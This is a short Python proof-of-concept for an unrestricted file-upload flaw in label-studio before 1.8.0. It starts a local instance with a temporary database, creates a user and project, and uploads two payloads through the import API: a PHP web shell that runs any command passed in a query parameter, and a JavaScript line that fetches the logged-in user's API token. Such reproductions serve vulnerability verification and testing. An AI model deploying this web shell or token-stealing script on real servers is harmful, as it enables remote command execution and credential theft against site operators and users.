"""SNYK-PYTHON-LABELSTUDIO-6347239: the import API of label-studio < 1.8.0
(POST /api/projects/<id>/import) stores uploaded files of any type under the upload directory,
where they are served back. Boot label-studio in-process (sqlite under /tmp), create a user and a
project, and upload exploit.js and shell.php as that user."""
import os
import sys

os.environ.update(LABEL_STUDIO_BASE_DATA_DIR="/tmp/ls-data", DJANGO_SETTINGS_MODULE="core.settings.label_studio",
                  SENTRY_DSN="", FRONTEND_SENTRY_DSN="")
import label_studio  # noqa: E402

sys.path.insert(0, os.path.dirname(label_studio.__file__))   # the app uses top-level imports
import django  # noqa: E402

django.setup()
from django.core.files.uploadedfile import SimpleUploadedFile  # noqa: E402
from django.core.management import call_command  # noqa: E402
from organizations.models import Organization  # noqa: E402
from projects.models import Project  # noqa: E402
from rest_framework.test import APIClient  # noqa: E402
from users.models import User  # noqa: E402

call_command("migrate", verbosity=0, interactive=False)
user = User.objects.create_user(email="user@example.test", password="pass", username="user")
user.active_organization = Organization.create_organization(created_by=user, title="org")
user.save()
project = Project.objects.create(title="p", created_by=user, organization=user.active_organization,
                                 label_config='<View><Text name="text" value="$text"/></View>')
client = APIClient()
client.force_authenticate(user=user)

for name, content in (("exploit.js", b"fetch('/api/current-user/token').then(r=>r.text())"),
                      ("shell.php", b"<?php system($_GET['c']); ?>")):
    r = client.post(f"/api/projects/{project.id}/import", {"file": SimpleUploadedFile(name, content)},
                    format="multipart")
    print("import", name, "->", r.status_code, r.content[:200])
